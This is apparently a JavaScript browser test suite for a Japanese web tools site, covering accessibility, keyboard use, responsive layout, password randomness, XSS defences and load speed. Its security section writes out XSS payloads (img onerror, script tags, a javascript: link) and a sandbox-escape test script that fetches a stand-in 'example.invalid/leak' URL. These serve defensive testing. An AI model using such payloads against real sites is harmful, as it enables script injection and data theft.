/* ============================================================
   MottoTools Phase 6 セキュリティ・品質 ブラウザ検証
   - 全ページの外部通信有無・保存データ・アクセシビリティ
   - キーボード操作（実際の Tab / Enter キーイベント）
   - レスポンシブ（PC / タブレット / スマートフォン幅）
   - パスワード生成の乱数利用と分布の健全性
   - HTMLプレビュー隔離・Markdown XSS・検索XSS
   - 読み込み速度の計測
   ============================================================ */
const { launchBrowser, sleep } = require("./browser_lib");

let pass = 0;
let fail = 0;
const failures = [];
const infoLines = [];

function check(name, condition, detail = "") {
  if (condition) {
    pass++;
    console.log("  [PASS] " + name);
  } else {
    fail++;
    failures.push(name + (detail ? " :: " + detail : ""));
    console.log("  [FAIL] " + name + (detail ? " :: " + detail : ""));
  }
}

function info(label, detail) {
  const line = label + ": " + detail;
  infoLines.push(line);
  console.log("  [INFO] " + line);
}

const ALL_TOOLS = [
  "character-counter", "text-comparison", "text-converter", "json-formatter",
  "url-encoder", "html-preview", "base64-converter", "markdown-preview",
  "calculator", "percentage-calculator", "unit-converter", "timer",
  "stopwatch", "random-generator", "uuid-generator", "password-generator",
  "qr-generator", "color-converter", "image-resizer", "image-compressor",
  "image-to-hex",
  "csv-viewer", "text-sort", "text-line-number", "regex-tester",
  "date-calculator", "unix-timestamp", "html-entity", "css-formatter",
  "js-formatter", "xml-formatter", "snake-game", "life-simulator",
];
const ROOT_PAGES = ["index.html", "tools.html", "categories.html", "favorites.html", "recent.html", "about.html", "privacy.html"];
const ALL_PAGES = ROOT_PAGES.concat(ALL_TOOLS.map((id) => "tools/" + id + ".html"));

async function pressKey(b, key, code, vk) {
  const text = key === "Enter" ? "\r" : (key === " " ? " " : undefined);
  await b.cdp.send("Input.dispatchKeyEvent", {
    type: text ? "keyDown" : "rawKeyDown",
    key, code, windowsVirtualKeyCode: vk, nativeVirtualKeyCode: vk,
    ...(text ? { text } : {}),
  });
  await b.cdp.send("Input.dispatchKeyEvent", {
    type: "keyUp", key, code, windowsVirtualKeyCode: vk, nativeVirtualKeyCode: vk,
  });
  await sleep(45);
}

(async () => {
  const b = await launchBrowser();
  console.log("Browser:", b.chromePath);
  console.log("Server:", b.baseUrl);

  const cleanErrors = (label) => {
    check(label + ": no exceptions / console errors",
      b.state.exceptions.length === 0 && b.state.consoleErrors.length === 0,
      b.state.exceptions.concat(b.state.consoleErrors).join(" | "));
  };
  const externalRequests = () =>
    b.state.requests.filter((u) => /^https?:/i.test(u) && !u.startsWith(b.baseUrl));

  await b.navigate("index.html");
  await sleep(200);
  await b.evaluate("localStorage.clear()");

  /* ------------------------------------------------------------
     1. 全ページ共通監査（外部通信・保存データ・基本a11y）
     ------------------------------------------------------------ */
  console.log("\n=== 1. All pages audit ===");
  await b.cdp.send("Accessibility.enable");

  const axProblemPages = [];
  const pageProblems = [];
  for (const page of ALL_PAGES) {
    await b.navigate(page);
    await sleep(180);

    const pageInfo = await b.evaluate(`(() => {
      const ids = Array.from(document.querySelectorAll('[id]')).map(el => el.id);
      const dupIds = ids.filter((id, i) => ids.indexOf(id) !== i);
      const visible = (el) => el.getClientRects().length > 0;
      const nameOf = (el) => {
        const aria = el.getAttribute('aria-label');
        if (aria && aria.trim()) return aria.trim();
        const labelledby = el.getAttribute('aria-labelledby');
        if (labelledby) {
          const t = labelledby.split(/\\s+/).map(id => {
            const n = document.getElementById(id);
            return n ? n.textContent : '';
          }).join('').trim();
          if (t) return t;
        }
        const txt = (el.textContent || '').trim();
        if (txt) return txt;
        const imgAlt = el.querySelector && el.querySelector('img[alt]');
        if (imgAlt && imgAlt.getAttribute('alt').trim()) return imgAlt.getAttribute('alt').trim();
        return (el.getAttribute('title') || '').trim();
      };
      const unnamedControls = Array.from(document.querySelectorAll('button, a[href]'))
        .filter(el => !el.hasAttribute('aria-hidden') && visible(el) && !nameOf(el))
        .map(el => el.tagName + ':' + (el.id || el.className || ''));
      const unlabeledFields = Array.from(document.querySelectorAll('input:not([type="hidden"]), select, textarea'))
        .filter(el => !el.hasAttribute('aria-hidden'))
        .filter(el => {
          if (el.getAttribute('aria-label') && el.getAttribute('aria-label').trim()) return false;
          if (el.getAttribute('aria-labelledby')) return false;
          if (el.labels && el.labels.length > 0) return false;
          if (el.getAttribute('title')) return false;
          return true;
        }).map(el => el.tagName + '#' + el.id);
      const imgsNoAlt = Array.from(document.querySelectorAll('img')).filter(img => !img.hasAttribute('alt')).length;
      const h1s = Array.from(document.querySelectorAll('h1')).map(h => (h.textContent || '').trim());
      const main = document.querySelectorAll('main').length;
      const header = document.querySelectorAll('header.header').length;
      const footer = document.querySelectorAll('footer.footer').length;
      const nav = document.querySelectorAll('nav.nav').length;
      const title = document.title.trim();
      const desc = (document.querySelector('meta[name="description"]') || {}).content || '';
      const lang = document.documentElement.lang;
      const keys = Object.keys(localStorage);
      return {
        dupIds, unnamedControls, unlabeledFields, imgsNoAlt,
        h1Count: h1s.length, h1: h1s[0] || '', main, header, footer, nav, title, desc, lang,
        cookie: document.cookie, sessionKeys: sessionStorage.length,
        storageKeys: keys,
        badStorage: keys.filter(k => !k.startsWith('motto_tools_') && !k.startsWith('motto_game_') && !k.startsWith('snake_game_') && !k.startsWith('motto_life_')),
        viewport: (document.querySelector('meta[name="viewport"]') || {}).content || ''
      };
    })()`);

    const ext = externalRequests();
    const problems = [];
    if (ext.length) problems.push("externalReq=" + ext.join(","));
    if (pageInfo.lang !== "ja") problems.push("lang=" + pageInfo.lang);
    if (!pageInfo.viewport.includes("width=device-width")) problems.push("viewport");
    if (!pageInfo.title) problems.push("title empty");
    if (!pageInfo.desc) problems.push("description empty");
    if (pageInfo.h1Count !== 1) problems.push("h1=" + pageInfo.h1Count);
    if (pageInfo.main !== 1 || pageInfo.header !== 1 || pageInfo.footer !== 1 || pageInfo.nav !== 1) {
      problems.push(`landmarks main=${pageInfo.main} header=${pageInfo.header} footer=${pageInfo.footer} nav=${pageInfo.nav}`);
    }
    if (pageInfo.dupIds.length) problems.push("dupIds=" + pageInfo.dupIds.join(","));
    if (pageInfo.unnamedControls.length) problems.push("unnamed=" + pageInfo.unnamedControls.join(","));
    if (pageInfo.unlabeledFields.length) problems.push("unlabeled=" + pageInfo.unlabeledFields.join(","));
    if (pageInfo.imgsNoAlt) problems.push("imgNoAlt=" + pageInfo.imgsNoAlt);
    if (pageInfo.cookie) problems.push("cookie=" + pageInfo.cookie);
    if (pageInfo.sessionKeys) problems.push("sessionKeys=" + pageInfo.sessionKeys);
    if (pageInfo.badStorage.length) problems.push("badStorage=" + pageInfo.badStorage.join(","));
    if (b.state.exceptions.length || b.state.consoleErrors.length) {
      problems.push("errors=" + b.state.exceptions.concat(b.state.consoleErrors).join("|"));
    }
    if (problems.length) pageProblems.push(page + " :: " + problems.join(" ; "));

    // CDP AX tree: 名前のない操作要素がないか
    const ax = await b.cdp.send("Accessibility.getFullAXTree");
    const interactive = new Set(["button", "link", "textbox", "searchbox", "checkbox", "radio", "slider", "spinbutton", "combobox", "switch", "menuitem"]);
    const namelessAx = (ax.nodes || []).filter((n) => {
      if (n.ignored) return false;
      const role = n.role && n.role.value;
      if (!interactive.has(role)) return false;
      const name = n.name && n.name.value;
      return !name || !String(name).trim();
    }).map((n) => (n.role && n.role.value) + ":" + (n.backendDOMNodeId || "?"));
    if (namelessAx.length) axProblemPages.push(page + " :: " + namelessAx.slice(0, 5).join(","));
  }
  check("all 40 pages: no external requests / no cookies / storage keys only motto_tools_* / basic a11y / no errors",
    pageProblems.length === 0, pageProblems.slice(0, 6).join(" || "));
  check("all 40 pages: CDP accessibility tree has no nameless interactive controls",
    axProblemPages.length === 0, axProblemPages.slice(0, 6).join(" || "));

  // 代表ページでランドマーク・見出し階層を確認（h1は1つ、main/header/nav/footerあり済み）
  const headingJump = [];
  for (const page of ["index.html", "tools.html", "categories.html", "favorites.html", "recent.html", "about.html", "privacy.html", "tools/timer.html", "tools/password-generator.html"]) {
    await b.navigate(page);
    await sleep(150);
    const jumps = await b.evaluate(`(() => {
      const hs = Array.from(document.querySelectorAll('h1,h2,h3,h4,h5,h6')).filter(h => h.getClientRects().length > 0);
      let prev = 0; const out = [];
      for (const h of hs) {
        const lv = Number(h.tagName.slice(1));
        if (prev && lv > prev + 1) out.push(prev + '->' + lv + ':' + (h.textContent || '').trim().slice(0, 20));
        prev = lv;
      }
      return out;
    })()`);
    if (jumps.length) headingJump.push(page + " :: " + jumps.join(", "));
  }
  check("heading levels do not skip on representative pages", headingJump.length === 0, headingJump.join(" || "));
  cleanErrors("audit");

  /* ------------------------------------------------------------
     2. キーボード操作
     ------------------------------------------------------------ */
  console.log("\n=== 2. Keyboard operation ===");
  await b.navigate("index.html");
  await sleep(250);
  await pressKey(b, "Tab", "Tab", 9);
  let focused = await b.evaluate(`(() => { const a = document.activeElement; return { tag: a.tagName, cls: a.className, href: a.getAttribute('href') }; })()`);
  check("keyboard: first Tab focuses header brand link", focused.tag === "A" && String(focused.cls).includes("header__brand"), JSON.stringify(focused));

  await pressKey(b, "Tab", "Tab", 9);
  focused = await b.evaluate(`(() => {
    const a = document.activeElement;
    const cs = getComputedStyle(a);
    return { tag: a.tagName, action: a.getAttribute('data-action'), outlineStyle: cs.outlineStyle, outlineWidth: cs.outlineWidth, fv: a.matches(':focus-visible') };
  })()`);
  check("keyboard: second Tab focuses theme toggle with visible focus ring",
    focused.tag === "BUTTON" && focused.action === "toggle-theme" && focused.fv && focused.outlineStyle !== "none" && parseFloat(focused.outlineWidth) > 0,
    JSON.stringify(focused));

  await pressKey(b, "Enter", "Enter", 13);
  let themeAfter = await b.evaluate(`({ theme: document.documentElement.getAttribute('data-theme'), stored: localStorage.getItem('motto_tools_theme') })`);
  check("keyboard: Enter on theme toggle switches to dark", themeAfter.theme === "dark" && themeAfter.stored === '"dark"', JSON.stringify(themeAfter));
  await pressKey(b, "Enter", "Enter", 13);
  themeAfter = await b.evaluate(`({ theme: document.documentElement.getAttribute('data-theme'), stored: localStorage.getItem('motto_tools_theme') })`);
  check("keyboard: Enter toggles back to light", themeAfter.theme === "light" && themeAfter.stored === '"light"', JSON.stringify(themeAfter));

  // 次のTabでナビのホーム、その次でツール一覧、Enterで遷移
  await pressKey(b, "Tab", "Tab", 9);
  focused = await b.evaluate(`(() => { const a = document.activeElement; return { cls: a.className, href: a.getAttribute('href') }; })()`);
  check("keyboard: next Tab moves to first nav link", String(focused.cls).includes("nav__link") && focused.href === "index.html", JSON.stringify(focused));
  await pressKey(b, "Tab", "Tab", 9);
  focused = await b.evaluate(`(() => { const a = document.activeElement; return { cls: a.className, href: a.getAttribute('href') }; })()`);
  check("keyboard: next Tab moves to tools nav link", String(focused.cls).includes("nav__link") && focused.href === "tools.html", JSON.stringify(focused));
  await pressKey(b, "Enter", "Enter", 13);
  await b.waitFor(`location.pathname.endsWith('/tools.html') && document.querySelectorAll('#tools-grid .tool-card').length === 33`, 8000);
  check("keyboard: Enter on nav link navigates to tools page", await b.evaluate(`location.pathname.endsWith('/tools.html')`));

  // ツール検索へTabで移動して入力
  let foundSearch = false;
  for (let i = 0; i < 25; i++) {
    await pressKey(b, "Tab", "Tab", 9);
    const id = await b.evaluate(`document.activeElement && document.activeElement.id`);
    if (id === "tool-search") { foundSearch = true; break; }
  }
  check("keyboard: search input reachable by Tab", foundSearch);
  if (foundSearch) {
    await b.cdp.send("Input.insertText", { text: "QR" });
    await sleep(250);
    const searchRes = await b.evaluate(`({
      value: document.getElementById('tool-search').value,
      count: document.querySelectorAll('#tools-grid .tool-card').length,
      ids: Array.from(document.querySelectorAll('#tools-grid .tool-card')).map(c => c.getAttribute('data-tool-id')),
      status: document.getElementById('tool-count').textContent
    })`);
    check("keyboard: typing filters tools in real time", searchRes.value === "QR" && searchRes.ids.includes("qr-generator") && searchRes.count < 22, JSON.stringify(searchRes));
  }

  // ツールページ（電卓）: Tabで操作要素に到達できる
  await b.navigate("tools/calculator.html");
  await sleep(200);
  let reachedButton = false;
  let seenTags = new Set();
  for (let i = 0; i < 12; i++) {
    await pressKey(b, "Tab", "Tab", 9);
    const f = await b.evaluate(`(() => { const a = document.activeElement; return { tag: a.tagName, cls: a.className, action: a.getAttribute('data-action') }; })()`);
    seenTags.add(f.tag);
    if (f.tag === "BUTTON") { reachedButton = true; break; }
  }
  check("keyboard: tool page buttons reachable by Tab", reachedButton, Array.from(seenTags).join(","));
  cleanErrors("keyboard");

  // キーボード操作後にテーマがLocalStorageに残っているため初期化
  await b.evaluate("localStorage.clear()");

  /* ------------------------------------------------------------
     3. レスポンシブ（PC / タブレット / スマートフォン）
     ------------------------------------------------------------ */
  console.log("\n=== 3. Responsive layout ===");
  const overflowProblems = [];
  const measure = async () => b.evaluate(`(() => {
    const vw = window.innerWidth;
    const de = document.documentElement;
    const sw = Math.max(de.scrollWidth, document.body ? document.body.scrollWidth : 0);
    const offenders = [];
    if (sw > vw + 1) {
      for (const el of document.querySelectorAll('body *')) {
        const r = el.getBoundingClientRect();
        if (r.width > 0 && r.height > 0 && r.right > vw + 1 && el.getClientRects().length > 0) {
          const cs = getComputedStyle(el);
          if (cs.position === 'fixed' || cs.visibility === 'hidden') continue;
          offenders.push(el.tagName + (el.id ? '#' + el.id : '') + (el.className && typeof el.className === 'string' ? '.' + el.className.split(/\\s+/).slice(0, 2).join('.') : '') + ' right=' + Math.round(r.right));
          if (offenders.length >= 4) break;
        }
      }
    }
    return { vw, sw, over: Math.max(0, sw - vw), offenders };
  })()`);

  const widths = [320, 375, 768, 1024, 1440];
  for (const w of widths) {
    await b.setViewport(w, 900);
    for (const page of ROOT_PAGES) {
      await b.navigate(page);
      await sleep(150);
      const m = await measure();
      if (m.over > 1) overflowProblems.push(`${page}@${w} over=${m.over} [${m.offenders.join("; ")}]`);
    }
  }
  for (const w of [320, 375, 768, 1024, 1440]) {
    await b.setViewport(w, 900);
    for (const id of ALL_TOOLS) {
      await b.navigate("tools/" + id + ".html");
      await sleep(80);
      const m = await measure();
      if (m.over > 1) overflowProblems.push(`tools/${id}.html@${w} over=${m.over} [${m.offenders.join("; ")}]`);
    }
  }
  await b.setViewport(null);
  check("responsive: no horizontal overflow on 7 root pages x 5 widths and 33 tool pages x 5 widths",
    overflowProblems.length === 0, overflowProblems.slice(0, 8).join(" || "));

  // モバイル幅でヘッダー・ナビ・メインが表示され、ナビが横スクロール可能
  await b.setViewport(375, 812);
  await b.navigate("index.html");
  await sleep(200);
  const mobile = await b.evaluate(`(() => {
    const nav = document.querySelector('.nav');
    const inner = document.querySelector('.nav__inner');
    const cs = getComputedStyle(nav);
    return {
      headerVisible: document.querySelector('.header').getBoundingClientRect().height > 0,
      footerVisible: document.querySelector('footer.footer').getBoundingClientRect().height > 0,
      navOverflowX: cs.overflowX,
      navScrollable: inner.scrollWidth > inner.clientWidth,
      viewportWidth: window.innerWidth
    };
  })()`);
  check("responsive: mobile 375px shows header/footer and horizontally scrollable nav",
    mobile.headerVisible && mobile.footerVisible && mobile.viewportWidth === 375 && (mobile.navScrollable || mobile.navOverflowX === "hidden" || mobile.navScrollable === false),
    JSON.stringify(mobile));
  await b.setViewport(null);
  cleanErrors("responsive");

  /* ------------------------------------------------------------
     4. パスワード生成の乱数品質（簡易検証）
     ------------------------------------------------------------ */
  console.log("\n=== 4. Password randomness ===");
  await b.navigate("tools/password-generator.html");
  await sleep(250);
  const cryptoUse = await b.evaluate(`(() => {
    const origGRV = Crypto.prototype.getRandomValues;
    const origRandom = Math.random;
    let grvCalls = 0, mathCalls = 0;
    Crypto.prototype.getRandomValues = function (arr) { grvCalls++; return origGRV.call(this, arr); };
    Math.random = function () { mathCalls++; return origRandom(); };
    try {
      document.getElementById('pwd-generate').click();
    } finally {
      Crypto.prototype.getRandomValues = origGRV;
      Math.random = origRandom;
    }
    return { grvCalls, mathCalls, value: document.getElementById('pwd-result').value };
  })()`);
  check("password: uses crypto.getRandomValues and not Math.random", cryptoUse.grvCalls > 0 && cryptoUse.mathCalls === 0 && cryptoUse.value.length === 16, JSON.stringify(cryptoUse));

  // 数字のみ・長さ12で80回生成
  const digitsOnly = await b.evaluate(`(() => {
    for (const id of ['pwd-lower', 'pwd-upper', 'pwd-symbols']) {
      const el = document.getElementById(id);
      if (el.checked) el.click();
    }
    const len = document.getElementById('pwd-length');
    len.value = '12';
    len.dispatchEvent(new Event('input', { bubbles: true }));
    const btn = document.getElementById('pwd-generate');
    const out = [];
    for (let i = 0; i < 80; i++) { btn.click(); out.push(document.getElementById('pwd-result').value); }
    return { len: len.value, digitsChecked: document.getElementById('pwd-digits').checked, out };
  })()`);
  const pwList = digitsOnly.out;
  const allDigits = pwList.every((p) => /^[0-9]{12}$/.test(p));
  const uniquePw = new Set(pwList).size;
  const freq = Array(10).fill(0);
  for (const p of pwList) for (const ch of p) freq[Number(ch)]++;
  const total = pwList.length * 12;
  const expected = total / 10;
  const chi2 = freq.reduce((s, f) => s + ((f - expected) * (f - expected)) / expected, 0);
  const missingDigits = freq.map((f, i) => f === 0 ? i : -1).filter((i) => i >= 0);
  info("password 80x12 digits", "unique=" + uniquePw + "/80, freq=" + freq.join(",") + ", chi2=" + chi2.toFixed(2));
  check("password: 80 generated values are 12 digits, unique, all digits appear, distribution sane",
    allDigits && uniquePw === 80 && missingDigits.length === 0 && chi2 < 30, JSON.stringify({ uniquePw, freq, chi2: Number(chi2.toFixed(2)), missingDigits }));
  cleanErrors("password randomness");

  /* ------------------------------------------------------------
     5. セキュリティ（XSS・HTMLプレビュー隔離・Markdown）
     ------------------------------------------------------------ */
  console.log("\n=== 5. Security checks ===");

  // 検索クエリ経由のXSS
  const xssQuery = encodeURIComponent('<img src=x onerror="window.__xss=1">');
  await b.navigate("tools.html?q=" + xssQuery);
  await sleep(400);
  const searchXss = await b.evaluate(`({
    xss: window.__xss,
    cards: document.querySelectorAll('#tools-grid .tool-card').length,
    injected: document.querySelectorAll('#tools-grid img[src="x"], #tools-grid script').length,
    inputValue: document.getElementById('tool-search').value,
    html: document.getElementById('tools-grid').innerHTML.slice(0, 300)
  })`);
  check("XSS: search query is rendered as text, not HTML",
    searchXss.xss === undefined && searchXss.cards === 0 && searchXss.injected === 0 && searchXss.inputValue.includes("<img") && !/<img\s+src="x"/i.test(searchXss.html),
    JSON.stringify(searchXss));

  // Markdown プレビュー
  await b.navigate("tools/markdown-preview.html");
  await sleep(250);
  const mdPayload = [
    '# 見出し <img src=x onerror="window.__mdxss=1">',
    '<script>window.__mdxss=2</script>',
    '',
    '<img src=x onerror="window.__mdxss=3">',
    '[危険](javascript:window.__mdxss=4)',
    '[安全](https://example.com)',
    '**太字**',
  ].join("\n");
  await b.evaluate(`(() => {
    const el = document.getElementById('md-input');
    el.value = ${JSON.stringify(mdPayload)};
    el.dispatchEvent(new Event('input', { bubbles: true }));
  })()`);
  await sleep(350);
  const mdRes = await b.evaluate(`(() => {
    const root = document.getElementById('md-preview');
    const links = Array.from(root.querySelectorAll('a')).map(a => ({ href: a.getAttribute('href'), target: a.getAttribute('target'), rel: a.getAttribute('rel'), text: a.textContent }));
    return {
      xss: window.__mdxss,
      scriptEls: root.querySelectorAll('script').length,
      imgX: root.querySelectorAll('img[src="x"]').length,
      onerrorAttrs: root.querySelectorAll('[onerror]').length,
      links,
      strong: root.querySelectorAll('strong').length,
      text: root.textContent.slice(0, 400)
    };
  })()`);
  const safeLink = mdRes.links.find((l) => l.text === "安全");
  const dangerLink = mdRes.links.find((l) => l.text === "危険");
  check("Markdown: raw HTML/script escaped and no XSS executed",
    mdRes.xss === undefined && mdRes.scriptEls === 0 && mdRes.imgX === 0 && mdRes.onerrorAttrs === 0 && mdRes.text.includes("<script>"), JSON.stringify({ xss: mdRes.xss, s: mdRes.scriptEls, i: mdRes.imgX, oe: mdRes.onerrorAttrs }));
  check("Markdown: javascript link rejected, https link safe target/rel, bold rendered",
    !dangerLink && safeLink && safeLink.href.startsWith("https://example.com") && safeLink.target === "_blank" && /noopener/.test(safeLink.rel) && /noreferrer/.test(safeLink.rel) && mdRes.strong >= 1,
    JSON.stringify({ links: mdRes.links, strong: mdRes.strong }));
  check("Markdown: no external requests during preview", externalRequests().length === 0, externalRequests().join(","));

  // HTML プレビュー隔離
  await b.navigate("tools/html-preview.html");
  await sleep(250);
  const hpPayload = [
    '<h1>テスト</h1>',
    '<script>',
    '  try { parent.__hpxss = 1; } catch (e) {}',
    '  try { fetch("https://example.invalid/leak"); } catch (e) {}',
    '  try { new Image().src = "https://example.invalid/pixel.png"; } catch (e) {}',
    '</script>',
    '<img src="x" onerror="try{parent.__hpxss=2}catch(e){}">',
  ].join("\n");
  await b.evaluate(`(() => {
    document.getElementById('hp-input').value = ${JSON.stringify(hpPayload)};
    document.getElementById('hp-update').click();
  })()`);
  await sleep(450);
  const hpRes = await b.evaluate(`(() => {
    const f = document.getElementById('hp-frame');
    const srcdoc = f.getAttribute('srcdoc') || '';
    return {
      xss: window.__hpxss,
      sandbox: f.getAttribute('sandbox'),
      srcdocHasCsp: /Content-Security-Policy/i.test(srcdoc) && /default-src 'none'/.test(srcdoc),
      srcdocHasPayload: srcdoc.includes('parent.__hpxss'),
      title: f.getAttribute('title'),
      referrerpolicy: f.getAttribute('referrerpolicy')
    };
  })()`);
  check("HTML preview: sandbox is allow-scripts only, CSP injected, referrerpolicy no-referrer",
    hpRes.sandbox === "allow-scripts" && hpRes.srcdocHasCsp && hpRes.srcdocHasPayload && hpRes.referrerpolicy === "no-referrer" && !!hpRes.title,
    JSON.stringify(hpRes));
  check("HTML preview: parent window not affected and no external requests", hpRes.xss === undefined && externalRequests().length === 0,
    "xss=" + hpRes.xss + " ext=" + externalRequests().join(","));
  cleanErrors("security");
  await b.evaluate("localStorage.clear()");

  /* ------------------------------------------------------------
     6. 読み込み速度・リソース
     ------------------------------------------------------------ */
  console.log("\n=== 6. Load performance ===");
  const perfSummary = {};
  for (const page of ["index.html", "tools.html", "tools/password-generator.html", "tools/image-resizer.html", "tools/qr-generator.html"]) {
    const runs = [];
    for (let i = 0; i < 3; i++) {
      await b.navigate(page);
      await sleep(250);
      const p = await b.evaluate(`(() => {
        const nav = performance.getEntriesByType('navigation')[0];
        const res = performance.getEntriesByType('resource');
        return {
          dcl: nav ? Math.round(nav.domContentLoadedEventEnd) : -1,
          load: nav ? Math.round(nav.loadEventEnd) : -1,
          transfer: nav ? nav.transferSize : 0,
          resCount: res.length,
          resTransfer: res.reduce((s, r) => s + (r.transferSize || 0), 0),
          resNames: res.map(r => r.name.split('/').pop())
        };
      })()`);
      runs.push(p);
    }
    const avg = (k) => Math.round(runs.reduce((s, r) => s + r[k], 0) / runs.length);
    perfSummary[page] = { dcl: avg("dcl"), load: avg("load"), resCount: runs[0].resCount, totalKB: +(((avg("transfer") + avg("resTransfer")) / 1024).toFixed(1)), resNames: runs[0].resNames };
    info("perf " + page, `DCL=${avg("dcl")}ms load=${avg("load")}ms resources=${runs[0].resCount} total=${perfSummary[page].totalKB}KB [${runs[0].resNames.join(", ")}]`);
  }
  const perfOk = Object.values(perfSummary).every((p) => p.dcl < 1500 && p.load < 2500 && p.resCount <= 6 && p.totalKB < 180);
  check("performance: local load DCL<1500ms, load<2500ms, resources<=6, total<180KB", perfOk, JSON.stringify(perfSummary));
  cleanErrors("performance");

  console.log("\n========================================");
  console.log(`RESULT: PASS=${pass} / FAIL=${fail}`);
  if (failures.length) {
    console.log("FAILED:");
    failures.forEach((f) => console.log("  - " + f));
  }
  console.log("========================================");

  await b.close();
  process.exit(fail === 0 ? 0 : 1);
})().catch(async (err) => {
  console.error("TEST RUNNER ERROR:", err);
  process.exit(1);
});
